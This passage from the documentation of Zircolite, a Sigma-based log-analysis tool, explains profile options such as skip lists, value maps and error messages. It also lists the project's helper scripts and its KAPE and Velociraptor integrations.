  detections, BITS jobs, remote desktop sessions, and auditd's SYSCALL, EXECVE and account
  records. The optional `title` supplies `EventTitle` for an [all-events timeline](Usage.md#all-events-timeline).
- **Skip list.** Fields that describe the log rather than the activity, shown in neither
  column. A field another column of the profile shows is left out too, and so is a field
  whose value is empty.
- **Value maps.** After a mapped value, `Details` and `ExtraFields` add its meaning in
  brackets: `LogonType: 3 (Network)`, `Status: 0xc000006a (wrong password)`. The value itself
  never changes, and rules always see it as logged. Quote a value YAML would read otherwise:
  `0x18` unquoted is the number 24, and `no` is `false`.
- **Errors.** A wrong key stops the run before any log is read, and the message names it, as
  in `details.layouts[3].show must be a non-empty list`.

## Zircolite Viewer

Packages and the offline viewer are described on the [Zircolite Viewer](Viewer.md) page.

## Other tools

The repository's own scripts are in `tools/`, documented in
[`tools/README.md`](https://github.com/wagga40/Zircolite/tree/master/tools):
`sigma-regression.py` runs the SigmaHQ regression suite against a ruleset,
`throughput-benchmark.py` compares Zircolite runs across settings or checkouts, and
`tool-benchmark.py` times Zircolite against Hayabusa and Chainsaw ([Benchmark](Benchmark.md)).

Zircolite also runs inside:

- [KAPE](https://www.kroll.com/en/services/cyber-risk/incident-response-litigation-support/kroll-artifact-parser-extractor-kape),
  through a [module](https://github.com/EricZimmerman/KapeFiles/tree/master/Modules/Apps/GitHub);
- [Velociraptor](https://github.com/Velocidex/velociraptor), through an
  [artifact](https://docs.velociraptor.app/exchange/artifacts/pages/windows.eventlogs.zircolite/).
